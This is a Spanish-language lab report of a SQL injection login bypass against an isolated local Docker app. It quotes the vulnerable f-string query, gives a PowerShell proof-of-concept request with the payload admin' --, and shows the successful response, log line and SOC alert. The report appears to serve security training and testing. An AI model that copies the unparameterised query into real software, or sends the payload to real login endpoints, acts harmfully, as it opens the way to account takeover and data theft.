# Informe de Ataque — SQL Injection en `/login`

## Resumen ejecutivo
- **Fecha de prueba:** 23 de diciembre de 2026
- **Entorno:** Laboratorio local aislado en Docker (`http://127.0.0.1:5000/login`)
- **Vulnerabilidad:** SQL Injection (CWE-89 / OWASP Top 10)
- **Severidad:** Crítica
- **Estado inicial:** Explotable (bypass completo de autenticación)

## Causa raíz
En `app-vulnerable/app.py`, el endpoint `POST /login` construía la consulta SQL concatenando directamente la entrada del usuario mediante una *f-string*, sin validar ni parametrizar los valores:

```python
query = f"SELECT * FROM users WHERE username = '{user}' AND password = '{pwd}'"
c.execute(query)
```

Al introducir una comilla simple (`'`) seguida del comentario SQL (`--`), el atacante cierra la cadena del campo `username` y anula la comprobación de la contraseña.

## Prueba de concepto (PoC)
Comando ejecutado desde PowerShell contra la API vulnerable:

```powershell
Invoke-RestMethod -Uri "http://127.0.0.1:5000/login" -Method Post -ContentType "application/json" -Body '{"username":"admin'' -- ","password":"x"}'
```

## Evidencia y resultado

- **Respuesta HTTP:** `200 OK`

```json
{
  "message": "Bienvenido admin",
  "status": "ok"
}
```

- **Registro en `logs/security.log`:**

```text
INFO | LOGIN_SUCCESS user=admin' --  ip=172.18.0.1
```

- **Detección SOC (`alert_notifier.py`):** Alerta crítica en `#alertas-soc` (`Posible SQL Injection detectado (LOGIN BYPASS)`).

## Impacto
Cualquier atacante con acceso al endpoint `/login` puede iniciar sesión como `admin` (o cualquier otro usuario existente) sin conocer la contraseña. En un entorno real, esto comprometería la confidencialidad e integridad de la aplicación y permitiría escalar el ataque hacia el resto de la base de datos.